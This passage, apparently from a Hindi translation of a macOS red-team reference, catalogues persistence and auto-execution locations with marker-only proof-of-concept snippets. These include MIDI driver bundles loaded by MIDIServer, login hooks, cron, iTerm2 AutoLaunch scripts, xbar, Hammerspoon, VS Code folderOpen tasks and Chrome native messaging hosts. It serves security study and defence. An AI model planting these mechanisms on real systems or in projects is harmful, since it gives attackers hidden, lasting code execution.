> यदि Terminal को **Full Disk Access** प्राप्त है, तो वह यह कार्रवाई पूरी कर सकेगा (ध्यान दें कि चलाया गया कमांड Terminal विंडो में दिखाई देगा)।

### <span class="translation-source-anchor" id="audio-plugins"></span>ऑडियो प्लगइन

लेख: [https://theevilbit.github.io/beyond/beyond_0013/](https://theevilbit.github.io/beyond/beyond_0013/)<sup>[[6]](#references)</sup>\
लेख: [https://posts.specterops.io/audio-unit-plug-ins-896d3434a882](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)<sup>[[7]](#references)</sup>

- सैंडबॉक्स को बायपास करने में उपयोगी: [✅](https://emojipedia.org/check-mark-button)
- TCC बायपास: [🟠](https://emojipedia.org/large-orange-circle)
  - आपको TCC की कुछ अतिरिक्त पहुँच मिल सकती है

#### <span class="translation-source-anchor" id="location-3"></span>स्थान

- **`/Library/Audio/Plug-Ins/HAL`**
  - रूट आवश्यक है
  - **ट्रिगर**: Core Audio सर्वर किसी संगत HAL डिवाइस प्लग-इन को लोड करता है; सर्वर रीस्टार्ट करने पर उसे फिर से खोजा जा सकता है
- **`/Library/Audio/Plug-ins/Components`**
  - रूट आवश्यक है
  - **ट्रिगर**: कोई ऑडियो होस्ट इंस्टॉल किए गए Audio Unit को खोजता और इंस्टैंशिएट करता है
- **`~/Library/Audio/Plug-ins/Components`**
  - **ट्रिगर**: कोई ऑडियो होस्ट इंस्टॉल किए गए Audio Unit को खोजता और इंस्टैंशिएट करता है
- **`/System/Library/Components`**
  - Apple द्वारा दिया गया, सिस्टम-संरक्षित स्थान
  - **ट्रिगर**: कोई ऑडियो होस्ट मेल खाते सिस्टम घटक को इंस्टैंशिएट करता है

#### <span class="translation-source-anchor" id="description"></span>विवरण

पिछले लेखों के अनुसार, **कुछ ऑडियो प्लग-इन संकलित करना** और उन्हें लोड करवाना संभव है।<sup>[[6]](#references)[[7]](#references)</sup>

HAL डिवाइस प्लग-इन और Audio Unit, लोड होने के अलग-अलग रास्ते हैं। [Apple की Audio Unit होस्टिंग गाइड](https://developer.apple.com/library/archive/documentation/MusicAudio/Conceptual/CoreAudioOverview/ARoadmaptoCommonTasks/ARoadmaptoCommonTasks.html) के अनुसार, होस्ट को किसी घटक को ढूँढ़कर इंस्टैंशिएट करना होता है; उसे स्कैन डायरेक्टरी में कॉपी करने या `coreaudiod` को रीस्टार्ट करने से अपने-आप यह साबित नहीं होता कि वह चला है। AUv2 प्लग-इन होस्ट प्रक्रिया में चलते हैं, जबकि [Apple के मौजूदा Audio Unit दिशानिर्देश](https://developer.apple.com/documentation/audiotoolbox/incorporating-audio-effects-and-instruments) के अनुसार macOS पर AUv3 डिफ़ॉल्ट रूप से एक अलग प्रक्रिया में चलता है। हस्ताक्षर, सैंडबॉक्स और लाइब्रेरी-सत्यापन की शर्तें होस्ट पर निर्भर करती हैं। शोध वाले Mac पर कोई ऑडियो प्लग-इन इंस्टॉल या निष्पादित नहीं किया गया।

### <span class="translation-source-anchor" id="coremidi-drivers-midiserver"></span>CoreMIDI ड्राइवर (MIDIServer)

लेख: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- सैंडबॉक्स को बायपास करने में उपयोगी: [✅](https://emojipedia.org/check-mark-button)
  - आपका कोड आपके ऐप के सैंडबॉक्स में नहीं, बल्कि `MIDIServer` प्रक्रिया के अंदर चलता है
- TCC बायपास: [🔴](https://emojipedia.org/large-red-circle)
  - `MIDIServer` अपने अलग `seatbelt` सैंडबॉक्स प्रोफ़ाइल में चलता है

#### <span class="translation-source-anchor" id="location-4"></span>स्थान

- **`~/Library/Audio/MIDI Drivers/*.plugin`**
  - रूट की आवश्यकता नहीं (उपयोगकर्ता द्वारा लिखने योग्य)
  - **ट्रिगर**: `MIDIServer` शुरू होता है या फिर से शुरू होता है। जब कोई प्रक्रिया पहली बार CoreMIDI का उपयोग करती है, तो यह मांग पर लॉन्च होता है (*Audio MIDI Setup*, GarageBand, कोई DAW या WebMIDI का उपयोग करने वाला पेज खोलने पर)
- **`/Library/Audio/MIDI Drivers/*.plugin`**
  - रूट की आवश्यकता है
  - **ट्रिगर**: ऊपर जैसा ही

#### <span class="translation-source-anchor" id="description--exploitation-5"></span>विवरण और शोषण

Apple का `MIDIServer` (`/System/Library/Frameworks/CoreMIDI.framework/MIDIServer`) `Audio/MIDI Drivers` डायरेक्टरी से MIDI **ड्राइवर** बंडल लोड करता है। यह बाइनरी Apple द्वारा हस्ताक्षरित है, लेकिन इसके साथ `com.apple.security.cs.disable-library-validation` एंटाइटलमेंट आता है, इसलिए यह ऐसे बंडल को लोड करेगा जो **अहस्ताक्षरित हो या किसी दूसरी टीम द्वारा तदर्थ रूप से हस्ताक्षरित हो**, जिससे एक अलग, Apple के स्वामित्व वाली प्रक्रिया के भीतर **रूट के बिना** कोड निष्पादन होता है।<sup>[[53]](#references)</sup>

macOS 26 पर सत्यापित (केवल-पठन):

```bash
# user-writable, no root needed
ls -ld ~/Library/"Audio/MIDI Drivers"            # exists, owned by the user
codesign -d --entitlements :- /System/Library/Frameworks/CoreMIDI.framework/MIDIServer 2>/dev/null \
  | grep disable-library-validation              # -> com.apple.security.cs.disable-library-validation
```

ड्राइवर एक मानक बंडल होता है जो `MIDIDriverInterface` फ़ैक्टरी एक्सपोर्ट करता है; पेलोड को फ़ैक्टरी/कंस्ट्रक्टर में रखने से यह `MIDIServer` द्वारा ड्राइवरों की गणना करते ही चलने लगता है। इसे बनाएं, `~/Library/Audio/MIDI Drivers/Evil.plugin` के रूप में रखें, फिर लॉग आउट या रीबूट किए बिना लोड ट्रिगर करें:

```bash
# starts MIDIServer, which scans the driver directories
open -a "Audio MIDI Setup"
```

### <span class="translation-source-anchor" id="quicklook-plugins"></span>QuickLook प्लगइन

लेखन: [https://theevilbit.github.io/beyond/beyond_0012/](https://theevilbit.github.io/beyond/beyond_0012/)<sup>[[8]](#references)</sup>

- सैंडबॉक्स को बायपास करने में उपयोगी: [✅](https://emojipedia.org/check-mark-button)
- TCC बायपास: [🟠](https://emojipedia.org/large-orange-circle)
  - आपको कुछ अतिरिक्त TCC एक्सेस मिल सकती है

#### <span class="translation-source-anchor" id="location-5"></span>स्थान

- `/System/Library/QuickLook`
- `/Library/QuickLook`
- `~/Library/QuickLook`
- `/Applications/AppNameHere/Contents/Library/QuickLook/`
- `~/Applications/AppNameHere/Contents/Library/QuickLook/`

#### <span class="translation-source-anchor" id="description--exploitation-6"></span>विवरण और शोषण

QuickLook प्लगइन तब निष्पादित किए जा सकते हैं जब आप **किसी फ़ाइल का पूर्वावलोकन ट्रिगर करते हैं** (Finder में फ़ाइल चुनकर स्पेस बार दबाएं) और **उस फ़ाइल प्रकार का समर्थन करने वाला प्लगइन** इंस्टॉल हो।<sup>[[8]](#references)</sup>

आप अपना QuickLook प्लगइन कंपाइल कर सकते हैं, उसे लोड करने के लिए पिछली जगहों में से किसी एक पर रख सकते हैं, फिर किसी समर्थित फ़ाइल पर जाकर उसे ट्रिगर करने के लिए स्पेस दबा सकते हैं।

ये पथ पुराने `.qlgenerator` बंडलों के लिए हैं; [Apple की Quick Look आर्किटेक्चर गाइड](https://developer.apple.com/library/archive/documentation/UserExperience/Conceptual/Quicklook_Programming_Guide/Articles/QLArchitecture.html) खोज क्रम और मेल खाने वाले फ़ाइल प्रकारों का विवरण देती है। वर्तमान Quick Look **ऐप एक्सटेंशन** किसी ऐप के साथ पैकेज किए जाते हैं और उनके पंजीकरण तथा निष्पादन के नियम अलग होते हैं। किसी जनरेटर की मौजूदगी से यह साबित नहीं होता कि वह टाइप चयन में जीतता है या उसका कोड Finder में ही चलता है। लेगेसी जनरेटर पथ की समीक्षा दस्तावेज़ों और निर्देशिका की मौजूदगी के आधार पर की गई; शोध Mac पर कोई जनरेटर इंस्टॉल या लोड नहीं किया गया।

### <span class="translation-source-anchor" id="loginlogout-hooks"></span>~~लॉगिन/लॉगआउट हुक~~

> [!CAUTION]
> यह मेरे लिए काम नहीं किया—न उपयोगकर्ता LoginHook के साथ, न रूट LogoutHook के साथ

**विवरण**: [https://theevilbit.github.io/beyond/beyond_0022/](https://theevilbit.github.io/beyond/beyond_0022/)<sup>[[9]](#references)</sup>

- सैंडबॉक्स को बायपास करने में उपयोगी: [✅](https://emojipedia.org/check-mark-button)
- TCC बायपास: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-6"></span>स्थान

- आपको `defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh` जैसा कुछ निष्पादित करने में सक्षम होना होगा
  - `Lo` `~/Library/Preferences/com.apple.loginwindow.plist` में स्थित है

ये अप्रचलित हैं, लेकिन उपयोगकर्ता के लॉग इन करने पर कमांड निष्पादित करने के लिए इस्तेमाल किए जा सकते हैं।<sup>[[9]](#references)</sup>

```bash
cat > $HOME/hook.sh << EOF
#!/bin/bash
echo 'My is: \`id\`' > /tmp/login_id.txt
EOF
chmod +x $HOME/hook.sh
defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh
defaults write com.apple.loginwindow LogoutHook /Users/$USER/hook.sh
```

यह सेटिंग `/Users/$USER/Library/Preferences/com.apple.loginwindow.plist` में संग्रहीत होती है

```bash
defaults read /Users/$USER/Library/Preferences/com.apple.loginwindow.plist
{
    LoginHook = "/Users/username/hook.sh";
    LogoutHook = "/Users/username/hook.sh";
    MiniBuddyLaunch = 0;
    TALLogoutReason = "Shut Down";
    TALLogoutSavesState = 0;
    oneTimeSSMigrationComplete = 1;
}
```

इसे हटाने के लिए:

```bash
defaults delete com.apple.loginwindow LoginHook
defaults delete com.apple.loginwindow LogoutHook
```

रूट उपयोगकर्ता वाला **`/private/var/root/Library/Preferences/com.apple.loginwindow.plist`** में संग्रहीत होता है

## <span class="translation-source-anchor" id="conditional-sandbox-bypass"></span>सशर्त सैंडबॉक्स बायपास

> [!TIP]
> यहाँ आपको ऐसे शुरुआती स्थान मिलेंगे जो **सैंडबॉक्स बायपास** के लिए उपयोगी हैं। इनके ज़रिए आप बस किसी चीज़ को **फ़ाइल में लिखकर** निष्पादित कर सकते हैं और विशिष्ट **इंस्टॉल किए गए प्रोग्रामों, उपयोगकर्ता की "असामान्य" गतिविधियों** या परिवेश जैसी **बहुत आम न होने वाली स्थितियों** पर निर्भर रह सकते हैं।

### <span class="translation-source-anchor" id="cron"></span>क्रॉन

**विवरण**: [https://theevilbit.github.io/beyond/beyond_0004/](https://theevilbit.github.io/beyond/beyond_0004/)<sup>[[10]](#references)</sup>

- सैंडबॉक्स को बायपास करने में उपयोगी: [✅](https://emojipedia.org/check-mark-button)
  - हालाँकि, आपको `crontab` बाइनरी निष्पादित करने में सक्षम होना होगा
  - या रूट होना होगा
- TCC बायपास: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-7"></span>स्थान

- **`/usr/lib/cron/tabs/`**
  - सीधे लिखने की पहुँच के लिए रूट होना आवश्यक है। यदि आप `crontab <file>` निष्पादित कर सकते हैं, तो रूट की आवश्यकता नहीं है
  - **ट्रिगर**: इंस्टॉल किए गए crontab में शेड्यूल। `at` और `periodic` नीचे अलग-अलग तंत्र हैं।

#### <span class="translation-source-anchor" id="description--exploitation-7"></span>विवरण और शोषण

**वर्तमान उपयोगकर्ता** के cron jobs की सूची इस कमांड से देखें:

```bash
crontab -l
```

सिस्टम के cron daemon की launchd plist में `QueueDirectories` प्रविष्टि `/usr/lib/cron/tabs` के लिए है; इंस्टॉल किए गए उपयोगकर्ता crontab वहीं रखे जाते हैं। अन्य उपयोगकर्ताओं के crontab देखने के लिए root की आवश्यकता होती है:

```bash
plutil -p /System/Library/LaunchDaemons/com.vix.cron.plist
ls -ld /usr/lib/cron/tabs
```

अस्थायी खाते में, केवल marker वाली उपयोगकर्ता cron प्रविष्टि को `crontab` से इंस्टॉल किया जा सकता है और उसे देखने के बाद हटाया जा सकता है। `crontab <file>` चलाने से **खाते का पूरा मौजूदा crontab बदल जाता है**, इसलिए यदि खाता अस्थायी नहीं है, तो पहले उसे सहेजें और बाद में बहाल करें:<sup>[[10]](#references)</sup>

```bash
lab=$(mktemp -d)
had_original=0
if crontab -l > "$lab/original" 2>/dev/null; then had_original=1; fi
cleanup_cron_poc() {
  if [ "$had_original" -eq 1 ]; then crontab "$lab/original"; else crontab -r; fi
  rm -r "$lab"
}
trap cleanup_cron_poc EXIT
printf '* * * * * /usr/bin/touch %s/ran\n' "$lab" > "$lab/new"
crontab "$lab/new"
sleep 65
test -e "$lab/ran" && echo 'cron fired'
```

### iTerm2

लेख: [https://theevilbit.github.io/beyond/beyond_0002/](https://theevilbit.github.io/beyond/beyond_0002/)<sup>[[11]](#references)</sup>

- सैंडबॉक्स को बायपास करने के लिए उपयोगी: [✅](https://emojipedia.org/check-mark-button)
- TCC बायपास: [✅](https://emojipedia.org/check-mark-button)
  - iTerm2 को पहले TCC अनुमतियाँ मिली हुई थीं

#### <span class="translation-source-anchor" id="locations-2"></span>स्थान

- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch`**
  - **ट्रिगर**: उस फ़ोल्डर में मौजूद योग्य Python API स्क्रिप्ट के साथ iTerm2 शुरू करें
- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt`**
  - **ट्रिगर**: iTerm2 शुरू करें; AppleScript स्टार्टअप हुक का दस्तावेज़ अलग से दिया गया है
- **`~/Library/Preferences/com.googlecode.iterm2.plist`**
  - **ट्रिगर**: ऐसी प्रोफ़ाइल सेशन बनाएँ जिसका कमांड या शुरुआती टेक्स्ट पेलोड चलाता हो

#### <span class="translation-source-anchor" id="description--exploitation-8"></span>विवरण और शोषण

[वर्तमान iTerm2 Python API गाइड](https://iterm2.com/python-api/tutorial/running.html#auto-run-scripts) `~/Library/Application Support/iTerm2/Scripts/AutoLaunch` में स्वतः चलने वाली **Python** स्क्रिप्टों का दस्तावेज़ देता है। यह इस बात की पुष्टि नहीं करता कि उस फ़ोल्डर में मौजूद कोई भी निष्पादन योग्य `.sh` फ़ाइल चलती है। अस्थायी खाते के लिए, इसे `~/Library/Application Support/iTerm2/Scripts/AutoLaunch/ht-marker.py` के रूप में सहेजें:

```python
import iterm2
from pathlib import Path

async def main(connection):
    Path('/tmp/ht-iterm-autolaunch-marker').touch()

iterm2.run_until_complete(main)
```

[वर्तमान iTerm2 AppleScript गाइड](https://iterm2.com/documentation-scripting.html) में अलग से `~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt` का दस्तावेज़ दिया गया है, जब आधुनिक फ़ोल्डर मौजूद न हो, तो पुराने `~/Library/Application Support/iTerm/Scripts/AutoLaunch.scpt` को वैकल्पिक रूप से इस्तेमाल किया जाता है। केवल marker वाला AppleScript यह है:

```applescript
do shell script "touch /tmp/iterm2-autolaunchscpt"
```

इन स्क्रिप्ट उदाहरणों की जाँच iTerm2 के दस्तावेज़ों के आधार पर की गई थी, सक्रिय डेस्कटॉप सत्र में चलाकर नहीं। अस्थायी खाते में परीक्षण के बाद, परीक्षण स्क्रिप्ट और क्रमशः `/tmp/ht-iterm-autolaunch-marker` या `/tmp/iterm2-autolaunchscpt` हटा दें।

**`~/Library/Preferences/com.googlecode.iterm2.plist`** में स्थित iTerm2 प्राथमिकताओं में प्रोफ़ाइल कमांड या शुरुआती टेक्स्ट निर्दिष्ट किया जा सकता है। बाद वाला किसी सेशन में टाइप किया जाता है; उसका निष्पादन इस पर निर्भर करता है कि कोई shell उसकी व्याख्या करे। [iTerm2 के प्रोफ़ाइल दस्तावेज़](https://iterm2.com/documentation-preferences-profiles-general.html) में बताया गया है कि उस प्रोफ़ाइल के साथ नया सेशन बनने पर कौन-सा कमांड चलता है।

यह सेटिंग iTerm2 की सेटिंग्ज़ में कॉन्फ़िगर की जा सकती है:

<figure><img src="../images/image (37).png" alt="" width="563"><figcaption></figcaption></figure>

और कमांड प्राथमिकताओं में दिखाई देता है:

```bash
plutil -p com.googlecode.iterm2.plist
{
  [...]
  "New Bookmarks" => [
    0 => {
      [...]
      "Initial Text" => "touch /tmp/iterm-start-command"
```

सुरक्षित आकलन के लिए, iTerm2 सेटिंग में चुनी गई प्रोफ़ाइल की जाँच करें या उसकी प्राथमिकता फ़ाइल की एक प्रति पढ़ें। चालू प्रोफ़ाइल में `Initial Text` बदलने से उपयोगकर्ता के सत्र प्रभावित होंगे, इसलिए शोध Mac पर कोई प्राथमिकता नहीं बदली गई।

### xbar

विवरण: [https://theevilbit.github.io/beyond/beyond_0007/](https://theevilbit.github.io/beyond/beyond_0007/)<sup>[[12]](#references)</sup>

- सैंडबॉक्स को बायपास करने में उपयोगी: [✅](https://emojipedia.org/check-mark-button)
  - लेकिन xbar इंस्टॉल होना चाहिए
- TCC बायपास: [✅](https://emojipedia.org/check-mark-button)
  - यह Accessibility अनुमतियों का अनुरोध करता है

#### <span class="translation-source-anchor" id="location-8"></span>स्थान

- **`~/Library/Application\ Support/xbar/plugins/`**
  - **ट्रिगर**: xbar चलने के बाद

#### <span class="translation-source-anchor" id="description-1"></span>विवरण

अगर लोकप्रिय प्रोग्राम [**xbar**](https://github.com/matryer/xbar) इंस्टॉल है, तो **`~/Library/Application\ Support/xbar/plugins/`** में एक शेल स्क्रिप्ट लिखना संभव है, जो xbar शुरू होने पर चलेगी:<sup>[[12]](#references)</sup>

```bash
cat > "$HOME/Library/Application Support/xbar/plugins/a.sh" << EOF
#!/bin/bash
touch /tmp/xbar
EOF
chmod +x "$HOME/Library/Application Support/xbar/plugins/a.sh"
```

### Hammerspoon

**विवरण**: [https://theevilbit.github.io/beyond/beyond_0008/](https://theevilbit.github.io/beyond/beyond_0008/)<sup>[[13]](#references)</sup>

- सैंडबॉक्स को बायपास करने में उपयोगी: [✅](https://emojipedia.org/check-mark-button)
  - लेकिन Hammerspoon इंस्टॉल होना चाहिए
- TCC बायपास: [✅](https://emojipedia.org/check-mark-button)
  - यह Accessibility अनुमतियों का अनुरोध करता है

#### <span class="translation-source-anchor" id="location-9"></span>स्थान

- **`~/.hammerspoon/init.lua`**
  - **ट्रिगर**: hammerspoon चलने के बाद

#### <span class="translation-source-anchor" id="description-2"></span>विवरण

[**Hammerspoon**](https://github.com/Hammerspoon/hammerspoon), **macOS** के लिए एक स्वचालन प्लेटफ़ॉर्म है, जो अपने कामकाज के लिए **LUA स्क्रिप्टिंग भाषा** का उपयोग करता है। विशेष रूप से, यह संपूर्ण AppleScript कोड के एकीकरण और शेल स्क्रिप्ट चलाने का समर्थन करता है, जिससे इसकी स्क्रिप्टिंग क्षमताएँ काफ़ी बढ़ जाती हैं।<sup>[[13]](#references)</sup>

ऐप एक ही फ़ाइल, `~/.hammerspoon/init.lua`, खोजता है और शुरू होने पर स्क्रिप्ट चलाता है।

```bash
mkdir -p "$HOME/.hammerspoon"
cat > "$HOME/.hammerspoon/init.lua" << EOF
hs.execute("/Applications/iTerm.app/Contents/MacOS/iTerm2")
EOF
```

### BetterTouchTool

- सैंडबॉक्स को बायपास करने में उपयोगी: [✅](https://emojipedia.org/check-mark-button)
  - लेकिन BetterTouchTool इंस्टॉल होना चाहिए
- TCC को बायपास करना: [✅](https://emojipedia.org/check-mark-button)
  - यह Automation-Shortcuts और Accessibility अनुमतियाँ माँगता है

#### <span class="translation-source-anchor" id="location-10"></span>स्थान

- एक स्क्रिप्ट फ़ाइल जिसे किसी सक्षम BetterTouchTool प्रीसेट में **पहले से संदर्भित** किया गया हो, या उस प्रीसेट का कॉन्फ़िगरेशन `~/Library/Application Support/BetterTouchTool/` में हो। स्क्रिप्ट का सटीक पथ इस पर निर्भर करता है कि प्रीसेट कैसे कॉन्फ़िगर किया गया था।

[BetterTouchTool की ऐक्शन संदर्भिका](https://docs.folivora.ai/docs/actions/action-definitions/) शेल-स्क्रिप्ट और बैकग्राउंड-कमांड ऐक्शन का दस्तावेज़ीकरण करती है। कॉन्फ़िगर किया गया कीबोर्ड, माउस, टच, विजेट या अन्य इवेंट तब घटित होना चाहिए, जब संबंधित प्रीसेट सक्रिय हो; [उसकी ट्रिगर गाइड](https://docs.folivora.ai/docs/configuration/new-trigger/) इस संयोजन को दिखाती है। एप्लिकेशन-सपोर्ट डायरेक्टरी में कोई बेतरतीब फ़ाइल ट्रिगर नहीं होती। बाहरी, लिखने योग्य स्क्रिप्ट लोड करने वाली पहले से कॉन्फ़िगर की गई ऐक्शन, लिखने से कोड चलाने तक पहुँचने का अधिक सीमित लक्ष्य है। कोड BetterTouchTool उपयोगकर्ता के खाते के रूप में चलता है और macOS द्वारा दी गई वास्तविक अनुमतियों के अधीन होता है। रिसर्च Mac पर `/Applications` में BetterTouchTool मौजूद नहीं था, इसलिए स्थानीय रूप से कोई प्रीसेट बदला या चलाया नहीं गया।

### Alfred

- सैंडबॉक्स को बायपास करने में उपयोगी: [✅](https://emojipedia.org/check-mark-button)
  - लेकिन Alfred इंस्टॉल होना चाहिए
- TCC को बायपास करना: [✅](https://emojipedia.org/check-mark-button)
  - यह Automation, Accessibility और यहाँ तक कि Full-Disk Access की अनुमतियाँ भी माँगता है

#### <span class="translation-source-anchor" id="location-11"></span>स्थान

- कोई स्क्रिप्ट या फ़ाइल जिसे इंस्टॉल किए गए Alfred वर्कफ़्लो में **पहले से संदर्भित** किया गया हो, या उपयोगकर्ता की कॉन्फ़िगर की गई `Alfred.alfredpreferences` डायरेक्टरी में मौजूद वह वर्कफ़्लो। प्राथमिकताओं की डायरेक्टरी सिंक की जा सकती है और उसका कोई एक सार्वभौमिक, निश्चित पथ नहीं है।

[Alfred की वर्कफ़्लो गाइड](https://www.alfredapp.com/help/workflows/) Powerpack की पूर्व-आवश्यकता और उसके UI के ज़रिए इंस्टॉलेशन का वर्णन करती है। इंस्टॉल किए गए वर्कफ़्लो का हॉटकी, कीवर्ड या अन्य कॉन्फ़िगर किया गया ट्रिगर सक्रिय होना चाहिए; [Alfred का हॉटकी उदाहरण](https://www.alfredapp.com/help/workflows/triggers/hotkey/creating-a-hotkey-workflow/) स्क्रिप्ट ऐक्शन दिखाता है। [Alfred की एनवायरनमेंट संदर्भिका](https://www.alfredapp.com/help/workflows/script-environment-variables/) चुने गए प्राथमिकता पथ को `alfred_preferences` के रूप में उपलब्ध कराती है। किसी अपंजीकृत वर्कफ़्लो फ़ाइल को किसी मनमानी डायरेक्टरी में डालने से यह साबित नहीं होता कि वह इंस्टॉल या चलाई जाएगी। कोड, साइन इन किए हुए Alfred उपयोगकर्ता के रूप में उसके वास्तविक macOS अनुमतियों के साथ चलता है। रिसर्च Mac पर `/Applications` में Alfred मौजूद नहीं था, इसलिए इस तरीके का आकलन केवल दस्तावेज़ों के आधार पर किया गया।

### <span class="translation-source-anchor" id="raycast-script-commands-and-extension-refresh"></span>Raycast Script Commands और एक्सटेंशन रीफ़्रेश

- **लिखने का लक्ष्य:** एक निष्पादन योग्य स्क्रिप्ट, ऐसी डायरेक्टरी में जिसे Raycast Settings → Script Commands के अंतर्गत **पहले से जोड़ा गया** हो। Raycast किसी मनमाने ढंग से बनाई गई नई डायरेक्टरी को स्कैन नहीं करता। [Raycast की Script Commands गाइड](https://manual.raycast.com/script-commands) में डायरेक्टरी पंजीकरण का विवरण है।
- **ट्रिगर और पहचान:** कोई उपयोगकर्ता इंडेक्स किए गए कमांड को चलाता है, कॉन्फ़िगर की गई हॉटकी या फ़ॉलबैक उसे चलाता है, या Raycast किसी `inline` स्क्रिप्ट को उसके कॉन्फ़िगर किए गए `@raycast.refreshTime` पर रीफ़्रेश करता है। स्क्रिप्ट, उसके इंटरप्रेटर के माध्यम से, साइन इन किए हुए Raycast उपयोगकर्ता के रूप में चलती है। [अपस्ट्रीम मेटाडेटा संदर्भ](https://github.com/raycast/script-commands#metadata) स्वचालित रीफ़्रेश को केवल inline कमांड तक सीमित रखता है, और [Raycast का एक्सटेंशन मेनिफ़ेस्ट](https://github.com/raycast/extensions/blob/main/docs/information/manifest.md) इंस्टॉल किए गए `no-view` या `menu-bar` एक्सटेंशन कमांड के लिए अलग से `interval` का समर्थन करता है। सिर्फ़ एक सामान्य स्क्रिप्ट कमांड जोड़ने से उसका शेड्यूल तय नहीं होता।

पंजीकृत स्क्रिप्ट डायरेक्टरी वाले एक अस्थायी खाते के लिए, केवल मार्कर लिखने वाली inline स्क्रिप्ट यह है:

```bash
#!/bin/bash
# @raycast.schemaVersion 1
# @raycast.title Auto-start marker
# @raycast.mode inline
# @raycast.refreshTime 1m
/usr/bin/touch /tmp/ht-raycast-refresh-marker
echo ready
```

इसे पंजीकृत डायरेक्टरी में सेव करें, इसे निष्पादन योग्य बनाएँ और Raycast को इसे रीफ़्रेश करने दें। फिर उस फ़ाइल और `/tmp/ht-raycast-refresh-marker` को हटाएँ। रिसर्च Mac पर Raycast अपने सामान्य `/Applications` नाम से नहीं मिला, इसलिए यह दस्तावेज़ों पर आधारित है और इसे स्थानीय रूप से चलाया नहीं गया। Accessibility, Automation और फ़ाइल अनुमतियाँ macOS के अनुमति संकेतों के अधीन रहती हैं।

### <span class="translation-source-anchor" id="visual-studio-code-automatic-workspace-tasks"></span>Visual Studio Code के स्वचालित वर्कस्पेस टास्क

- **लिखने का लक्ष्य:** उस वर्कस्पेस के भीतर `.vscode/tasks.json` जिसे उपयोगकर्ता खोलेगा।
- **ट्रिगर:** VS Code में वह वर्कस्पेस खोलना, लेकिन केवल तभी जब फ़ोल्डर विश्वसनीय हो **और** स्वचालित टास्क की अनुमति दी गई हो। अविश्वसनीय वर्कस्पेस में स्वचालित टास्क कभी नहीं चलते; डिफ़ॉल्ट सेटिंग पहले स्वचालित रन से पहले उपयोगकर्ता से पूछती है। [VS Code टास्क दस्तावेज़](https://code.visualstudio.com/docs/debugtest/tasks#_run-behavior) और [वर्कस्पेस ट्रस्ट दस्तावेज़](https://code.visualstudio.com/docs/editing/workspaces/workspace-trust) इन दोनों शर्तों का विवरण देते हैं।
- **निष्पादन पहचान:** कॉन्फ़िगर किए गए टास्क प्रोसेस के माध्यम से VS Code उपयोगकर्ता का खाता। यह एप्लिकेशन-विशिष्ट निष्पादन है, लॉगिन पर चलने वाली स्थायित्व व्यवस्था नहीं।

एक **नए, अस्थायी वर्कस्पेस** में, यह केवल मार्कर लिखने वाला टास्क `.vscode/tasks.json` में रखें:

```json
{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "autostart-marker",
      "type": "process",
      "command": "/usr/bin/touch",
      "args": ["${workspaceFolder}/.autostart-task-ran"],
      "problemMatcher": [],
      "runOptions": { "runOn": "folderOpen" }
    }
  ]
}
```

विश्वसनीय वर्कस्पेस खोलने और स्वचालित टास्क की अनुमति देने के बाद, `.autostart-task-ran` की जाँच करें। सफ़ाई के लिए टास्क प्रविष्टि और मार्कर हटाएँ। **Microsoft के दस्तावेज़ों और इंस्टॉल किए गए VS Code 1.139.1 बंडल के आधार पर इसकी पुष्टि की गई थी; इसे सक्रिय डेस्कटॉप सत्र में नहीं चलाया गया।**

### <span class="translation-source-anchor" id="chrome-native-messaging-hosts"></span>Chrome नेटिव मैसेजिंग होस्ट

- **लिखने का लक्ष्य:** वर्तमान उपयोगकर्ता के लिए `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/<host-name>.json`, या सभी उपयोगकर्ताओं के लिए `/Library/Google/Chrome/NativeMessagingHosts/<host-name>.json` (इसके लिए एडमिन के रूप में लिखना आवश्यक है)। Chromium और Chrome for Testing अलग-अलग डायरेक्टरी इस्तेमाल करते हैं; [Chrome की मौजूदा पाथ तालिका](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging#native-messaging-host-location) देखें।
- **ट्रिगर:** `nativeMessaging` अनुमति वाला इंस्टॉल किया गया Chrome एक्सटेंशन, मेनिफ़ेस्ट में दिए गए सटीक होस्ट नाम का उपयोग करके `chrome.runtime.connectNative()` या `chrome.runtime.sendNativeMessage()` को कॉल करता है। इसके बाद Chrome होस्ट एक्ज़ीक्यूटेबल शुरू करता है। केवल Chrome खोलने से कोई मनमाना नया नेटिव होस्ट एक्ज़ीक्यूट नहीं होता; कॉल करने वाला एक्सटेंशन न हो तो मेनिफ़ेस्ट बनाने से कुछ नहीं होता। [Chrome की नेटिव मैसेजिंग गाइड](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging) इस हैंडशेक का विवरण देती है।
- **एक्ज़ीक्यूशन पहचान:** Chrome उपयोगकर्ता का खाता। मेनिफ़ेस्ट में एक्ज़ीक्यूटेबल का पूर्ण पाथ देना और कॉल करने वाले एक्सटेंशन के ऑरिजिन को स्पष्ट रूप से अनुमति देना ज़रूरी है।

परीक्षण एक्सटेंशन वाले अस्थायी ब्राउज़र खाते में, फ़ाइलों की निम्नलिखित जोड़ी लिखने से एक्ज़ीक्यूशन तक के संबंध को दर्शाती है। मेनिफ़ेस्ट का फ़ाइल नाम उसके `name` से मेल खाना चाहिए, और `TEST_EXTENSION_ID` की जगह उस एक्सटेंशन की वास्तविक ID डालनी होगी:

```json
{
  "name": "org.hacktricks.marker",
  "description": "Native messaging marker test",
  "path": "/absolute/path/to/ht-native-host.sh",
  "type": "stdio",
  "allowed_origins": ["chrome-extension://TEST_EXTENSION_ID/"]
}
```

इस JSON को `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/org.hacktricks.marker.json` के रूप में सेव करें। मेनिफ़ेस्ट के `path` पर मार्कर लिखने वाला एक्ज़ीक्यूटेबल यह हो सकता है:

```sh
#!/bin/sh
/usr/bin/touch "$HOME/Library/Caches/ht-native-host-ran"
exit 0
```

